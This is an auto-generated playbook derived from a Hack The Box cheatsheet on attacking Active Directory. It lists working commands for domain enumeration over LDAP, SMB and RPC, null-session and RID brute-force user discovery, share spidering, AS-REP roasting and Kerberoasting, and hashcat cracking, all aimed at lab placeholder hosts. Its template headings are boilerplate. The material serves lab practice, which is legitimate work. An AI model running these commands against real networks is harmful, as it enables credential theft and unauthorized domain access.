# Active Directory Attack Cheatsheet

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-EDA5F975E491149A`
> Repository: momenbasel/htb-writeups
> Original path: resources/cheatsheets/active-directory.md
> Source: https://github.com/momenbasel/htb-writeups/blob/a3a1efa73e3a935bc423941ac622fde48475b6c6/resources/cheatsheets/active-directory.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** Hack The Box
**Difficulty:** 

## Description

Public hack the box write-up for Active Directory Attack Cheatsheet.

## Concept

Public hack the box write-up for Active Directory Attack Cheatsheet.

## Objective

Reproduce the documented solution for Active Directory Attack Cheatsheet and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3
- Documented command 4

## Tools

python, hashcat, smbclient, crackmapexec, impacket, bloodhound, evil-winrm

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

```bash
# SharpHound (Windows)
.\SharpHound.exe -c All -d domain.htb --zipfilename loot.zip

# BloodHound.py (Linux)
bloodhound-python -d domain.htb -u user -p 'password' -ns 10.10.10.X -c all

# NetExec BloodHound
nxc ldap 10.10.10.X -u user -p 'pass' -d domain.htb --bloodhound -ns 10.10.10.X --collection All
```

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

```bash
# Anonymous bind
ldapsearch -x -H ldap://10.10.10.X -b "DC=domain,DC=htb"

# Authenticated
ldapsearch -x -H ldap://10.10.10.X -D "user@domain.htb" -w 'password' -b "DC=domain,DC=htb"

# Find users
ldapsearch -x -H ldap://10.10.10.X -D "user@domain.htb" -w 'pass' -b "DC=domain,DC=htb" "(objectClass=user)" sAMAccountName

# Find computers
ldapsearch -x -H ldap://10.10.10.X -D "user@domain.htb" -w 'pass' -b "DC=domain,DC=htb" "(objectClass=computer)" name

# NetExec LDAP
nxc ldap 10.10.10.X -u user -p pass -d domain.htb --users
nxc ldap 10.10.10.X -u user -p pass -d domain.htb --groups
```

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

```bash
# Null session
nxc smb 10.10.10.X -u '' -p '' --shares
smbclient -N -L //10.10.10.X

# Authenticated shares
nxc smb 10.10.10.X -u user -p pass --shares
smbclient //10.10.10.X/share -U 'user%pass'

# RID brute force (find users)
nxc smb 10.10.10.X -u '' -p '' --rid-brute

# Spider shares for sensitive files
nxc smb 10.10.10.X -u user -p pass -M spider_plus
```

### exploitation: Documented command 4

Run the documented command 4 and inspect its output.

```bash
# Null session RPC
rpcclient -U "" -N 10.10.10.X
rpcclient> enumdomusers
rpcclient> enumdomgroups
rpcclient> queryuser 0x1f4

# enum4linux-ng
enum4linux-ng -A 10.10.10.X
```

### exploitation: Documented command 5

Run the documented command 5 and inspect its output.

```bash
# Find AS-REP roastable users
impacket-GetNPUsers domain.htb/ -usersfile users.txt -format hashcat -outputfile asrep.hash -dc-ip 10.10.10.X

# With credentials
impacket-GetNPUsers domain.htb/user:pass -request -format hashcat -outputfile asrep.hash

# Crack
hashcat -m 18200 asrep.hash /usr/share/wordlists/rockyou.txt
```

### exploitation: Documented command 6

Run the documented command 6 and inspect its output.

```bash
# Impacket
impacket-GetUserSPNs domain.htb/user:pass -request -outputfile kerberoast.hash

# NetExec
nxc ldap 10.10.10.X -u user -p pass -d domain.htb --kerberoasting kerberoast.hash

# Rubeus (Windows)
.\Rubeus.exe kerberoast /outfile:kerberoast.hash

# Crack
hashcat -m 13100 kerberoast.hash /usr/share/wordlists/rockyou.txt
```

## Source

- Repository: `momenbasel/htb-writeups`
- Path: `resources/cheatsheets/active-directory.md`
- Commit: `a3a1efa73e3a935bc423941ac622fde48475b6c6`
- URL: https://github.com/momenbasel/htb-writeups/blob/a3a1efa73e3a935bc423941ac622fde48475b6c6/resources/cheatsheets/active-directory.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
